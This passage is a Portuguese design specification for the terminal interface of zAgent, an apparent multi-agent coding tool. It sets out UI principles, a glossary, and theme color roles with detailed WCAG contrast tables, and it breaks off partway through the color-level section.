# zAgent: design da TUI (v0.2)

Proposta do designer (fase 0) para a v0.2 enxuta. Este documento define o portal, o monitor, as telas novas, as abas do tmux, as cores, os textos e as teclas. A meta é que dê para implementar sem adivinhar. O app desktop (Electron) está congelado e fica fora daqui.

Base: o plano aprovado (v0.2), o código de hoje (`src/cli/intro.ts`, `src/cli/monitor.ts`, `src/cli/index.ts`) e a base de cores do programador C (`src/cli/tui/theme.ts`, `src/cli/tui/color.ts`, `src/core/util/width.ts`, `src/core/util/sanitize.ts`). Quando este documento pede uma mudança nesse código, ela está listada na seção 2.8.

Sumário

0. Como ler
1. Princípios
2. Cores (papéis, temas, níveis de cor, tmux, mudanças no código do C)
3. Portal
4. Monitor
5. Telas novas (aprovações, diff, juntar, apagar, limpeza, abrir projeto, troca de projeto, configurações, retomar, integrar)
6. Abas do tmux
7. Textos
8. Acessibilidade
9. Teclas
10. Fora do escopo e sugestões
11. Pontos em aberto

## 0. Como ler

### 0.1 Desenhos

- Cada desenho tem uma moldura `+-- 60 colunas --+` com bordas `|`. A moldura não faz parte da tela: o conteúdo começa na coluna depois do `|`.
- Larguras usadas: 60 colunas (celular no Termux), 110 colunas (PC) e 46 colunas (o painel do monitor no layout largo de 110 colunas).
- Todo caractere dos desenhos ocupa exatamente 1 coluna. Isso foi conferido com a tabela East Asian Width do Unicode (seção 8.5).
- `_` marca o cursor de um campo de texto.
- Os desenhos não mostram cor. O texto diz qual papel de cor cada parte usa (`accent`, `warn` etc.). Os papéis estão na seção 2.
- Quando um desenho junta vários estados, eles aparecem empilhados e separados por uma linha vazia.

### 0.2 Escopo da v0.2

Fica na v0.2:

- monitor largo e estreito;
- abas de vários projetos: `[` e `]`, contadores dos outros projetos e aprovação pendente visível em todas as abas;
- fila de aprovações (`a`), com os caracteres invisíveis do comando à mostra, o motivo do revisor, aprovar e recusar;
- diff (`d`), prévia de merge e merge (`M`), apagar (`D`), limpeza (`C`);
- retomar (`r`) e o estado "interrompido";
- ajuda (`?`) e tela de configurações (`,`);
- portal: qualquer tecla pula a animação; menu com os agentes, "Cor do portal" (com prévia ao vivo) e "Configurações";
- temas.

Sai para a v0.3: o modo Container e os agentes Codex CLI, Gemini CLI, Cursor CLI e personalizado. Nenhuma tela da v0.2 mostra essas coisas. Na v0.2 os agentes são só Claude Code e OpenCode, e os dois têm guarda de comandos. Por isso a v0.2 não tem o selo "sem guarda" nem o selo de modo (Terminal ou Container) nos cards. Ideias para a v0.3 estão na seção 10.

### 0.3 Glossário

Os textos da interface usam sempre estes termos (seção 7.1).

| Termo | O que é |
|---|---|
| agente principal | O agente da aba do projeto (Claude Code ou OpenCode). Você conversa com ele direto, na interface dele. |
| agente paralelo | Agente criado pelo principal ou pela tecla `n`. Roda sozinho, no próprio worktree, e aparece como um card no monitor. |
| monitor | O painel do zAgent com os cards dos agentes paralelos de um projeto. |
| hub | O processo do zAgent que serve todos os projetos de uma sessão do tmux. Os monitores são clientes dele. |
| card | O bloco de um agente paralelo no monitor: estado, nome, últimas ações e rodapé. |
| aprovação | Pedido de um agente para rodar um comando perigoso ou catastrófico. Fica na fila global (tecla `a`). |
| revisor de comandos | O agente (haiku, por padrão) que decide os comandos perigosos na política "Revisão por agente". |
| revisor da integração | O agente que a tecla `i` cria para revisar a branch de integração. No card aparece o selo `integração`. |
| juntar | Fazer merge da branch do agente na branch do projeto (tecla `M`). |
| interrompido | Estado de um agente que rodava quando o zAgent fechou. `r` retoma. |
| worktree | A pasta isolada de cada agente, em `.zagent/worktrees/<nome>`, numa branch `zagent/<nome>`. |

### 0.4 Notação de teclas

`enter`, `esc`, `tab`, `espaço`, `backspace`, `Ctrl+C`, `Ctrl+U`, `↑ ↓ ← →`. Letras são sensíveis a maiúsculas: `d` e `D` são teclas diferentes.

## 1. Princípios

1. **Terminal primeiro.** Tudo é texto numa grade de células. Nada depende de mouse, imagem, fonte especial, emoji ou ligadura.
2. **Legível em 60 colunas.** Toda tela tem versão de 60 colunas. Com mais largura, a tela mostra mais dados (colunas extras, textos longos), nunca mais funções: tudo que existe em 110 existe em 60. O mínimo é 40×10. Abaixo disso, o monitor mostra só "Aumente a janela (mínimo 40×10)."
3. **Tudo pelo teclado, mouse nunca é necessário.** Toda ação tem tecla. Nenhuma ação depende de clique, rolagem do mouse ou seleção com o mouse.
4. **Estado nunca só por cor.** Cada estado tem símbolo, rótulo em texto e cor. Sem cor, a tela continua completa (seção 2.5).
5. **Ação destrutiva diz o que apaga.** A confirmação cita a pasta, a branch e os commits que somem. Quanto maior o risco, mais forte a confirmação (seção 5.1).
6. **Calma.** Só o portal tem animação. O monitor não pisca nem anima: redesenha por diferença, no máximo 10 vezes por segundo.
7. **Nada some sem aviso.** Texto cortado termina em `…`. Lista cortada mostra "↓ mais N abaixo" ou "↑ mais N acima". Um comando para aprovar nunca é cortado sem aviso, e dá para ver o comando inteiro antes de aprovar.
8. **Texto de fora é dado, não interface.** Tudo que vem de um agente ou do git passa pelo `sanitize` (`src/core/util/sanitize.ts`) antes de ir à tela (seção 8.6).
9. **Mesmas palavras em toda parte.** Um termo por coisa (seção 0.3 e seção 7).
10. **O padrão é seguro.** Teclas destrutivas pedem confirmação. `esc` nunca apaga nem confirma nada. `enter` nunca confirma uma ação que apaga trabalho não juntado.

## 2. Cores

### 2.1 Papéis

O código pinta por papel, nunca por cor fixa. São os 20 papéis de `ROLES` em `src/cli/tui/theme.ts` mais um papel novo, `surface` (seção 2.8). Não existe papel `failed`: o estado ERRO usa `error`.

| Papel | Onde aparece | Contraste mínimo |
|---|---|---|
| `bg` | Fundo do portal e do monitor. O monitor pinta o fundo inteiro. | fundo |
| `surface` (novo) | Fundo da barra de cima (cabeçalho), da barra de teclas, das caixas (prévia do tema, confirmações) e da barra de status do tmux. | fundo |
| `selection` | Fundo da linha de cabeça do card escolhido e do item escolhido em listas e menus. | fundo |
| `fg` | Texto normal. | 4,5:1 |
| `muted` | Texto secundário: tempo, custo, contagem de ações, dicas, rótulos de campo, o traço `│` do card. | 4,5:1 |
| `accent` | Marca do produto e foco: o ` z ` do cabeçalho, o `❯`, títulos de tela, o valor `‹ ›` do campo escolhido, a borda do painel ativo no tmux. | 4,5:1 |
| `accent2` | A letra da tecla nas barras de teclas e na ajuda; nomes de branch e caminhos no detalhe. | 4,5:1 |
| `border` | Linhas `─ │ ┌ ┐ └ ┘` das caixas e a borda dos painéis inativos no tmux. Não é texto. | 3:1 |
| `ok` | Mensagens de sucesso (`✓ …`), linhas `+` do diff. | 4,5:1 |
| `error` | Mensagens de erro (`✗ …`), linhas `-` do diff, estado ERRO. | 4,5:1 |
| `warn` | Aprovação pendente: `! aprovar`, `! 2 aprovações`, a contagem regressiva; avisos com `!`. | 4,5:1 |
| `danger` | Nível PERIGOSO na fila de aprovações; "NÃO foi juntada" ao apagar. | 4,5:1 |
| `catastrophic` | Nível CATASTRÓFICO e o `!!`. Sempre em negrito. | 4,5:1 |
| `running` … `done` | Símbolo e rótulo do estado no card e os contadores do cabeçalho: `running` RODANDO, `queued` NA FILA, `preparing` PREPARANDO, `waiting` ESPERANDO, `interrupted` INTERROMPIDO, `skipped` PULADO, `stopped` PARADO, `done` PRONTO. ERRO usa `error`. | 4,5:1 |

Regras de contraste (WCAG 2.1, critérios 1.4.3 e 1.4.11), conferidas em todos os temas:

- papel de texto: 4,5:1 ou mais sobre `bg`, `surface` e `selection`, nas cores de 24 bits e também nas cores 256 da tabela;
- `border`: 3:1 ou mais sobre `bg` e sobre fundos comuns de terminal (`#000000` e `#1E1E1E`), porque as bordas do tmux ficam sobre o fundo do terminal;
- selo invertido (texto na cor de `bg` sobre a cor do papel, como em `!! CATASTRÓFICO`): 4,5:1 ou mais para `accent`, `warn`, `danger`, `catastrophic`, `ok` e `error`.

### 2.2 As três decisões pedidas pelo C

**1. `DEEP_PURPLE` e `WHITE` do portal.** Não viram papéis de interface. Cada tema ganha uma paleta `art`, separada dos papéis, usada só na animação e na arte do portal: `deep`, `main`, `bright`, `sky` e `core`. No tema Portal, `art` reproduz o `intro.ts` de hoje: `deep` = `DEEP_PURPLE` [70,24,150], `main` = `PURPLE` [138,63,252], `bright` = `BLUE` [40,110,255], `sky` = `SKY` [110,180,255] e `core` = `WHITE` [255,255,255]. O fundo da arte é o `bg` do tema.

Motivo: `PURPLE` dá 4,09:1 sobre o fundo, e `BLUE` dá 3,28:1 sobre `selection`. Os dois servem para arte, que é decorativa, mas não para texto. Por isso todo texto do portal usa papéis de interface: o título em `fg` e negrito, o item escolhido em `accent`, avisos em `warn`, dicas em `muted`. Hoje o `intro.ts` escreve o aviso de agente não instalado em `PURPLE`. Isso muda para `warn`. A moldura do item escolhido pode continuar pulsando entre `bright` e `main`, porque é borda: as duas passam 3:1 sobre o fundo.

**2. Cores provisórias.**

| Papel | No C hoje | Decisão | Motivo |
|---|---|---|---|
| `catastrophic` | `#FF005F` (197) | muda para `#FF5F87` (204) | `#FF005F` dá 3,73:1 sobre `selection`, e o comando catastrófico aparece justamente na linha escolhida da fila de aprovações. `#FF5F87` dá 7,05 / 6,22 / 4,98 (bg / surface / selection). Continua o vermelho-rosado mais forte do tema e vem sempre com negrito, `!!` e o rótulo CATASTRÓFICO. |
| `preparing` | `SKY` `#6EB4FF` | muda para `#87D7FF` (117) | `SKY` cai no mesmo índice 256 (75) que `running` `#5FAFFF`: em 256 cores, PREPARANDO e RODANDO ficariam iguais. `#87D7FF` é mais claro e vira 117. |
| `interrupted` | `#D787FF` (177) | confirma | Passa com folga (8,57 / 7,56 / 6,05) e não repete a cor de nenhum outro estado nem de `warn`. Assim, INTERROMPIDO não se confunde com aprovação pendente. |

**3. Temas.** São cinco. O nome interno vai em `ui.theme` e o nome de exibição aparece no menu "Cor do portal".

| Nome interno | Nome no menu | Descrição no menu |
|---|---|---|
| `portal` | Portal | roxo e azul (padrão) |
| `aurora` | Aurora | verde-água e violeta |
| `nebulosa` | Nebulosa | rosa e lilás |
| `grafite` | Grafite | cinza e ciano, discreto |
| `alto-contraste` | Alto contraste | preto, branco e amarelo |

O tema `mono` do C sai. O Grafite cobre o caso "discreto", e quem quer tela sem cor usa `NO_COLOR=1`. Um `ui.theme` com nome desconhecido (inclusive `mono`) cai no Portal, como o `getTheme` já faz.

### 2.3 Tabelas por tema

Como ler as colunas:

- **Hex**: a cor em 24 bits (nível 3).
- **Contraste**: razão WCAG sobre `bg`, `surface` e `selection`. Para `border`, só sobre `bg`.
- **256**: o índice que o nível 2 usa, com a cor real do índice. É uma tabela explícita, não a conversão automática (seção 2.8, item 4). A coluna seguinte dá o contraste desse índice sobre os índices de `bg`, `surface` e `selection`.
- **16 cores**: a cor ANSI do nível 1 e o código SGR. "padrão (39)" é a cor de texto do próprio terminal.
- **Sem cor**: o atributo do nível 0.

No nível 2, `bg`, `surface` e `selection` viram cinzas da rampa 232–236. O matiz do fundo se perde, mas o contraste continua conferido.

#### Portal (`portal`): roxo e azul, o de hoje (padrão)

| Papel | Hex | Contraste: bg / surface / selection | 256 | Contraste 256: bg / surface / selection | 16 cores | Sem cor |
|---|---|---|---|---|---|---|
| bg | `#04040A` | fundo | 232 `#080808` | fundo | não pinta (49) | nada |
| surface | `#14142A` | fundo | 233 `#121212` | fundo | inverso (7) | inverso |
| selection | `#262648` | fundo | 235 `#262626` | fundo | negrito (1) | negrito (e o ❯) |
| fg | `#DADADA` | 14,63 / 12,91 / 10,34 | 253 `#DADADA` | 14,33 / 13,40 / 10,83 | padrão (39) | nada |
| muted | `#949494` | 6,74 / 5,95 / 4,76 | 246 `#949494` | 6,60 / 6,18 / 4,99 | padrão (39) | nada |
| accent | `#B08CFF` | 7,83 / 6,91 / 5,53 | 141 `#AF87FF` | 7,37 / 6,90 / 5,57 | brightmagenta (95) | negrito |
| accent2 | `#6EB4FF` | 9,38 / 8,28 / 6,63 | 75 `#5FAFFF` | 8,64 / 8,08 / 6,53 | brightcyan (96) | nada |
| ok | `#5FD787` | 11,25 / 9,93 / 7,95 | 78 `#5FD787` | 11,02 / 10,31 / 8,33 | brightgreen (92) | nada |
| error | `#FF5F5F` | 6,87 / 6,06 / 4,85 | 203 `#FF5F5F` | 6,73 / 6,29 / 5,08 | brightred (91) | negrito |
| warn | `#FFD75F` | 14,74 / 13,01 / 10,42 | 221 `#FFD75F` | 14,44 / 13,50 / 10,91 | brightyellow (93) | negrito |
| danger | `#FFAF5F` | 11,25 / 9,93 / 7,95 | 215 `#FFAF5F` | 11,01 / 10,30 / 8,32 | yellow (33) | negrito |
| catastrophic | `#FF5F87` | 7,05 / 6,22 / 4,98 | 204 `#FF5F87` | 6,90 / 6,46 / 5,22 | brightred (91) | negrito + inverso |
| running | `#5FAFFF` | 8,83 / 7,79 / 6,24 | 75 `#5FAFFF` | 8,64 / 8,08 / 6,53 | brightcyan (96) | nada |
| queued | `#949494` | 6,74 / 5,95 / 4,76 | 246 `#949494` | 6,60 / 6,18 / 4,99 | padrão (39) | nada |
| preparing | `#87D7FF` | 12,85 / 11,34 / 9,08 | 117 `#87D7FF` | 12,58 / 11,77 / 9,51 | cyan (36) | nada |
| waiting | `#949494` | 6,74 / 5,95 / 4,76 | 246 `#949494` | 6,60 / 6,18 / 4,99 | padrão (39) | nada |
| interrupted | `#D787FF` | 8,57 / 7,56 / 6,05 | 177 `#D787FF` | 8,39 / 7,85 / 6,34 | brightmagenta (95) | negrito |
| skipped | `#949494` | 6,74 / 5,95 / 4,76 | 246 `#949494` | 6,60 / 6,18 / 4,99 | padrão (39) | nada |
| stopped | `#949494` | 6,74 / 5,95 / 4,76 | 246 `#949494` | 6,60 / 6,18 / 4,99 | padrão (39) | nada |
| done | `#5FD787` | 11,25 / 9,93 / 7,95 | 78 `#5FD787` | 11,02 / 10,31 / 8,33 | brightgreen (92) | nada |
| border | `#6A6A90` | 3,97 (só bg) | 60 `#5F5F87` | 3,31 (só bg) | brightblack (90) | nada |

Selos invertidos (texto na cor bg sobre a cor do papel): accent 7,83, warn 14,74, danger 11,25, catastrophic 7,05, ok 11,25, error 6,87. Borda sobre fundo de terminal: preto 4,08, cinza 1E 3,24.

#### Aurora (`aurora`): verde-água e violeta

| Papel | Hex | Contraste: bg / surface / selection | 256 | Contraste 256: bg / surface / selection | 16 cores | Sem cor |
|---|---|---|---|---|---|---|
| bg | `#030A0A` | fundo | 232 `#080808` | fundo | não pinta (49) | nada |
| surface | `#0F2020` | fundo | 234 `#1C1C1C` | fundo | inverso (7) | inverso |
| selection | `#1C3636` | fundo | 236 `#303030` | fundo | negrito (1) | negrito (e o ❯) |
| fg | `#DCEBE6` | 16,23 / 13,68 / 10,47 | 254 `#E4E4E4` | 15,75 / 13,40 / 10,38 | padrão (39) | nada |
| muted | `#93B0A8` | 8,57 / 7,23 / 5,53 | 109 `#87AFAF` | 8,37 / 7,13 / 5,52 | padrão (39) | nada |
| accent | `#5EE6C8` | 12,96 / 10,92 / 8,36 | 79 `#5FD7AF` | 11,28 / 9,60 / 7,43 | brightcyan (96) | negrito |
| accent2 | `#C79BFF` | 9,09 / 7,66 / 5,86 | 183 `#D7AFFF` | 10,93 / 9,30 / 7,21 | brightmagenta (95) | nada |
| ok | `#8BE07A` | 12,40 / 10,45 / 8,00 | 113 `#87D75F` | 11,36 / 9,67 / 7,49 | brightgreen (92) | nada |
| error | `#FF7373` | 7,56 / 6,37 / 4,88 | 210 `#FF8787` | 8,65 / 7,36 / 5,70 | brightred (91) | negrito |
| warn | `#FFD75F` | 14,39 / 12,13 / 9,28 | 221 `#FFD75F` | 14,44 / 12,28 / 9,51 | brightyellow (93) | negrito |
| danger | `#FF9F5A` | 9,85 / 8,30 / 6,35 | 215 `#FFAF5F` | 11,01 / 9,37 / 7,26 | yellow (33) | negrito |
| catastrophic | `#FF7096` | 7,62 / 6,42 / 4,91 | 204 `#FF5F87` | 6,90 / 5,87 / 4,55 | brightred (91) | negrito + inverso |
| running | `#5FD7FF` | 12,03 / 10,14 / 7,76 | 81 `#5FD7FF` | 12,06 / 10,27 / 7,95 | brightcyan (96) | nada |
| queued | `#93B0A8` | 8,57 / 7,23 / 5,53 | 109 `#87AFAF` | 8,37 / 7,13 / 5,52 | padrão (39) | nada |
| preparing | `#AFD7FF` | 13,30 / 11,21 / 8,58 | 153 `#AFD7FF` | 13,34 / 11,35 / 8,79 | cyan (36) | nada |
| waiting | `#93B0A8` | 8,57 / 7,23 / 5,53 | 109 `#87AFAF` | 8,37 / 7,13 / 5,52 | padrão (39) | nada |
| interrupted | `#FFAFFF` | 12,20 / 10,28 / 7,87 | 219 `#FFAFFF` | 12,23 / 10,41 / 8,06 | brightmagenta (95) | negrito |
| skipped | `#93B0A8` | 8,57 / 7,23 / 5,53 | 109 `#87AFAF` | 8,37 / 7,13 / 5,52 | padrão (39) | nada |
| stopped | `#93B0A8` | 8,57 / 7,23 / 5,53 | 109 `#87AFAF` | 8,37 / 7,13 / 5,52 | padrão (39) | nada |
| done | `#8BE07A` | 12,40 / 10,45 / 8,00 | 113 `#87D75F` | 11,36 / 9,67 / 7,49 | brightgreen (92) | nada |
| border | `#4F7A72` | 4,15 (só bg) | 66 `#5F8787` | 5,06 (só bg) | brightblack (90) | nada |

Selos invertidos (texto na cor bg sobre a cor do papel): accent 12,96, warn 14,39, danger 9,85, catastrophic 7,62, ok 12,40, error 7,56. Borda sobre fundo de terminal: preto 4,36, cinza 1E 3,46.

#### Nebulosa (`nebulosa`): rosa e lilás

| Papel | Hex | Contraste: bg / surface / selection | 256 | Contraste 256: bg / surface / selection | 16 cores | Sem cor |
|---|---|---|---|---|---|---|
| bg | `#0A0408` | fundo | 232 `#080808` | fundo | não pinta (49) | nada |
| surface | `#22121D` | fundo | 233 `#121212` | fundo | inverso (7) | inverso |
| selection | `#3A2033` | fundo | 235 `#262626` | fundo | negrito (1) | negrito (e o ❯) |
| fg | `#F0DCE8` | 15,58 / 13,74 / 11,23 | 254 `#E4E4E4` | 15,75 / 14,73 / 11,90 | padrão (39) | nada |
| muted | `#BC9AAF` | 8,11 / 7,15 / 5,84 | 139 `#AF87AF` | 6,59 / 6,16 / 4,98 | padrão (39) | nada |
| accent | `#FF7AC6` | 8,56 / 7,55 / 6,17 | 212 `#FF87D7` | 9,25 / 8,65 / 6,99 | brightmagenta (95) | negrito |
| accent2 | `#C3A6FF` | 9,89 / 8,72 / 7,12 | 183 `#D7AFFF` | 10,93 / 10,23 / 8,26 | brightwhite (97) | nada |
| ok | `#5FD787` | 11,18 / 9,86 / 8,06 | 78 `#5FD787` | 11,02 / 10,31 / 8,33 | brightgreen (92) | nada |
| error | `#FF6B6B` | 7,32 / 6,46 / 5,28 | 203 `#FF5F5F` | 6,73 / 6,29 / 5,08 | brightred (91) | negrito |
| warn | `#FFD75F` | 14,64 / 12,91 / 10,55 | 221 `#FFD75F` | 14,44 / 13,50 / 10,91 | brightyellow (93) | negrito |
| danger | `#FF9F5A` | 10,02 / 8,84 / 7,22 | 215 `#FFAF5F` | 11,01 / 10,30 / 8,32 | yellow (33) | negrito |
| catastrophic | `#FF5C8A` | 6,92 / 6,10 / 4,98 | 204 `#FF5F87` | 6,90 / 6,46 / 5,22 | brightred (91) | negrito + inverso |
| running | `#7FB8FF` | 9,87 / 8,70 / 7,11 | 75 `#5FAFFF` | 8,64 / 8,08 / 6,53 | brightcyan (96) | nada |
| queued | `#BC9AAF` | 8,11 / 7,15 / 5,84 | 139 `#AF87AF` | 6,59 / 6,16 / 4,98 | padrão (39) | nada |
| preparing | `#9FD0FF` | 12,52 / 11,04 / 9,02 | 153 `#AFD7FF` | 13,34 / 12,48 / 10,08 | cyan (36) | nada |
| waiting | `#BC9AAF` | 8,11 / 7,15 / 5,84 | 139 `#AF87AF` | 6,59 / 6,16 / 4,98 | padrão (39) | nada |
| interrupted | `#5FD7D7` | 11,79 / 10,40 / 8,50 | 80 `#5FD7D7` | 11,62 / 10,87 / 8,78 | brightcyan (96) | negrito |
| skipped | `#BC9AAF` | 8,11 / 7,15 / 5,84 | 139 `#AF87AF` | 6,59 / 6,16 / 4,98 | padrão (39) | nada |
| stopped | `#BC9AAF` | 8,11 / 7,15 / 5,84 | 139 `#AF87AF` | 6,59 / 6,16 / 4,98 | padrão (39) | nada |
| done | `#5FD787` | 11,18 / 9,86 / 8,06 | 78 `#5FD787` | 11,02 / 10,31 / 8,33 | brightgreen (92) | nada |
| border | `#80607A` | 3,75 (só bg) | 96 `#875F87` | 3,83 (só bg) | brightblack (90) | nada |

Selos invertidos (texto na cor bg sobre a cor do papel): accent 8,56, warn 14,64, danger 10,02, catastrophic 6,92, ok 11,18, error 7,32. Borda sobre fundo de terminal: preto 3,87, cinza 1E 3,07.

#### Grafite (`grafite`): cinza e ciano, discreto

| Papel | Hex | Contraste: bg / surface / selection | 256 | Contraste 256: bg / surface / selection | 16 cores | Sem cor |
|---|---|---|---|---|---|---|
| bg | `#121212` | fundo | 233 `#121212` | fundo | não pinta (49) | nada |
| surface | `#1E1E1E` | fundo | 234 `#1C1C1C` | fundo | inverso (7) | inverso |
| selection | `#303030` | fundo | 236 `#303030` | fundo | negrito (1) | negrito (e o ❯) |
| fg | `#E4E4E4` | 14,73 / 13,11 / 10,38 | 254 `#E4E4E4` | 14,73 / 13,40 / 10,38 | padrão (39) | nada |
| muted | `#ABABAB` | 8,16 / 7,26 / 5,75 | 248 `#A8A8A8` | 7,88 / 7,17 / 5,55 | padrão (39) | nada |
| accent | `#7DD3FC` | 11,24 / 10,00 / 7,92 | 117 `#87D7FF` | 11,77 / 10,71 / 8,29 | brightcyan (96) | negrito |
| accent2 | `#E4E4E4` | 14,73 / 13,11 / 10,38 | 254 `#E4E4E4` | 14,73 / 13,40 / 10,38 | brightwhite (97) | nada |
| ok | `#7FD88F` | 10,81 / 9,62 / 7,62 | 114 `#87D787` | 10,79 / 9,82 / 7,60 | brightgreen (92) | nada |
| error | `#FF7B72` | 7,43 / 6,61 / 5,23 | 210 `#FF8787` | 8,09 / 7,36 / 5,70 | brightred (91) | negrito |
| warn | `#F2CC60` | 12,12 / 10,78 / 8,54 | 221 `#FFD75F` | 13,50 / 12,28 / 9,51 | brightyellow (93) | negrito |
| danger | `#FFA657` | 9,67 / 8,61 / 6,82 | 215 `#FFAF5F` | 10,30 / 9,37 / 7,26 | yellow (33) | negrito |
| catastrophic | `#FF6E96` | 7,07 / 6,29 / 4,98 | 204 `#FF5F87` | 6,46 / 5,87 / 4,55 | brightred (91) | negrito + inverso |
| running | `#7DD3FC` | 11,24 / 10,00 / 7,92 | 117 `#87D7FF` | 11,77 / 10,71 / 8,29 | brightcyan (96) | nada |
| queued | `#ABABAB` | 8,16 / 7,26 / 5,75 | 248 `#A8A8A8` | 7,88 / 7,17 / 5,55 | padrão (39) | nada |
| preparing | `#B4E4FC` | 13,78 / 12,26 / 9,71 | 153 `#AFD7FF` | 12,48 / 11,35 / 8,79 | cyan (36) | nada |
| waiting | `#ABABAB` | 8,16 / 7,26 / 5,75 | 248 `#A8A8A8` | 7,88 / 7,17 / 5,55 | padrão (39) | nada |
| interrupted | `#D7AFFF` | 10,23 / 9,10 / 7,21 | 183 `#D7AFFF` | 10,23 / 9,30 / 7,21 | brightmagenta (95) | negrito |
| skipped | `#ABABAB` | 8,16 / 7,26 / 5,75 | 248 `#A8A8A8` | 7,88 / 7,17 / 5,55 | padrão (39) | nada |
| stopped | `#ABABAB` | 8,16 / 7,26 / 5,75 | 248 `#A8A8A8` | 7,88 / 7,17 / 5,55 | padrão (39) | nada |
| done | `#7FD88F` | 10,81 / 9,62 / 7,62 | 114 `#87D787` | 10,79 / 9,82 / 7,60 | brightgreen (92) | nada |
| border | `#6C6C6C` | 3,57 (só bg) | 242 `#6C6C6C` | 3,57 (só bg) | brightblack (90) | nada |

Selos invertidos (texto na cor bg sobre a cor do papel): accent 11,24, warn 12,12, danger 9,67, catastrophic 7,07, ok 10,81, error 7,43. Borda sobre fundo de terminal: preto 4,00, cinza 1E 3,17.

#### Alto contraste (`alto-contraste`): preto, branco e amarelo (texto com 6,5:1 ou mais)

| Papel | Hex | Contraste: bg / surface / selection | 256 | Contraste 256: bg / surface / selection | 16 cores | Sem cor |
|---|---|---|---|---|---|---|
| bg | `#000000` | fundo | 16 `#000000` | fundo | não pinta (49) | nada |
| surface | `#000000` | fundo | 16 `#000000` | fundo | inverso (7) | inverso |
| selection | `#1F1F1F` | fundo | 234 `#1C1C1C` | fundo | negrito (1) | negrito (e o ❯) |
| fg | `#FFFFFF` | 21,00 / 21,00 / 16,48 | 231 `#FFFFFF` | 21,00 / 21,00 / 17,04 | padrão (39) | nada |
| muted | `#D0D0D0` | 13,62 / 13,62 / 10,69 | 252 `#D0D0D0` | 13,62 / 13,62 / 11,05 | padrão (39) | nada |
| accent | `#00FFFF` | 16,75 / 16,75 / 13,15 | 51 `#00FFFF` | 16,75 / 16,75 / 13,59 | brightcyan (96) | negrito |
| accent2 | `#FFFFFF` | 21,00 / 21,00 / 16,48 | 231 `#FFFFFF` | 21,00 / 21,00 / 17,04 | brightwhite (97) | nada |
| ok | `#5CFF5C` | 15,91 / 15,91 / 12,49 | 83 `#5FFF5F` | 15,96 / 15,96 / 12,95 | brightgreen (92) | nada |
| error | `#FF8080` | 8,65 / 8,65 / 6,79 | 210 `#FF8787` | 9,07 / 9,07 / 7,36 | brightred (91) | negrito |
| warn | `#FFFF00` | 19,56 / 19,56 / 15,35 | 226 `#FFFF00` | 19,56 / 19,56 / 15,87 | brightyellow (93) | negrito |
| danger | `#FFB000` | 11,46 / 11,46 / 9,00 | 214 `#FFAF00` | 11,38 / 11,38 / 9,24 | yellow (33) | negrito |
| catastrophic | `#FF80A0` | 8,85 / 8,85 / 6,94 | 211 `#FF87AF` | 9,34 / 9,34 / 7,58 | brightred (91) | negrito + inverso |
| running | `#00FFFF` | 16,75 / 16,75 / 13,15 | 51 `#00FFFF` | 16,75 / 16,75 / 13,59 | brightcyan (96) | nada |
| queued | `#D0D0D0` | 13,62 / 13,62 / 10,69 | 252 `#D0D0D0` | 13,62 / 13,62 / 11,05 | padrão (39) | nada |
| preparing | `#A0FFFF` | 18,24 / 18,24 / 14,32 | 159 `#AFFFFF` | 18,57 / 18,57 / 15,07 | cyan (36) | nada |
| waiting | `#D0D0D0` | 13,62 / 13,62 / 10,69 | 252 `#D0D0D0` | 13,62 / 13,62 / 11,05 | padrão (39) | nada |
| interrupted | `#FFAFFF` | 12,83 / 12,83 / 10,07 | 219 `#FFAFFF` | 12,83 / 12,83 / 10,41 | brightmagenta (95) | negrito |
| skipped | `#D0D0D0` | 13,62 / 13,62 / 10,69 | 252 `#D0D0D0` | 13,62 / 13,62 / 11,05 | padrão (39) | nada |
| stopped | `#D0D0D0` | 13,62 / 13,62 / 10,69 | 252 `#D0D0D0` | 13,62 / 13,62 / 11,05 | padrão (39) | nada |
| done | `#5CFF5C` | 15,91 / 15,91 / 12,49 | 83 `#5FFF5F` | 15,96 / 15,96 / 12,95 | brightgreen (92) | nada |
| border | `#FFFFFF` | 21,00 (só bg) | 231 `#FFFFFF` | 21,00 (só bg) | brightwhite (97) | nada |

Selos invertidos (texto na cor bg sobre a cor do papel): accent 16,75, warn 19,56, danger 11,46, catastrophic 8,85, ok 15,91, error 8,65. Borda sobre fundo de terminal: preto 21,00, cinza 1E 16,67.

Referência para o nível 1: contraste das cores ANSI usadas, na paleta padrão do xterm, sobre preto: `brightblack` 5,24; `brightred` 5,25; `brightmagenta` 6,70; `cyan` 10,61; `yellow` 12,33; `brightgreen` 15,30; `brightcyan` 16,75; `brightyellow` 19,56; `brightwhite` 21,00. Cada terminal pode trocar essa paleta, então o nível 1 não tem contraste garantido (seção 11).

### 2.4 Arte do portal

Cores da paleta `art` de cada tema, com o índice 256 mais próximo:

| Tema | deep | main | bright | sky | core |
|---|---|---|---|---|---|
| Portal | `#461896` 54 | `#8A3FFC` 92 | `#286EFF` 27 | `#6EB4FF` 75 | `#FFFFFF` 231 |
| Aurora | `#0B4A44` 23 | `#14B8A6` 37 | `#7C3AED` 92 | `#5EE6C8` 79 | `#F0FFF8` 231 |
| Nebulosa | `#5A0F45` 53 | `#D9348F` 162 | `#8A3FFC` 92 | `#FF9AD5` 212 | `#FFF0FA` 255 |
| Grafite | `#2A2A2A` 235 | `#6B7280` 243 | `#7DD3FC` 117 | `#CBD5E1` 188 | `#FFFFFF` 231 |
| Alto contraste | `#303030` 236 | `#A0A0A0` 247 | `#FFFF00` 226 | `#00FFFF` 51 | `#FFFFFF` 231 |

Comportamento por nível:

- **24 bits**: mistura as cores como o `intro.ts` faz hoje, trocando as constantes pela paleta `art` do tema e `BG` pelo `bg` do tema.
- **256**: mistura em 24 bits e converte cada célula com `rgbTo256`. A arte é decorativa, então aqui a conversão automática serve.
- **16 cores**: `deep` e `main` viram a cor `accent` da coluna 16 do tema; `bright` e `sky` viram a cor `accent2`; `core` vira `brightwhite`; as estrelas usam a cor padrão do terminal. Sem degradê.
- **Sem cor**: a arte aparece só pela forma dos caracteres (`░ ▒ ▓ █ · : + ✦`), sem cor. O título fica em negrito.
- **`TERM=dumb`**: sem arte e sem animação. O portal vira o modo linha (seção 3.6).

### 2.5 Níveis de cor

A detecção é a do C (`detectColorLevel` em `src/cli/tui/color.ts`) e não muda: `FORCE_COLOR` de 0 a 3 vence; `NO_COLOR` não vazio ou `TERM=dumb` dá 0; `COLORTERM=truecolor` ou `24bit`, ou `TERM` terminado em `-direct`, dá 3; `TERM` terminado em `-256color` dá 2; o resto dá 1.

| Nível | Texto | Fundo (`bg`) | Barras (`surface`) | Seleção (`selection`) |
|---|---|---|---|---|
| 3 (24 bits) | Hex da tabela | pinta `bg` | pinta `surface` | pinta `selection` |
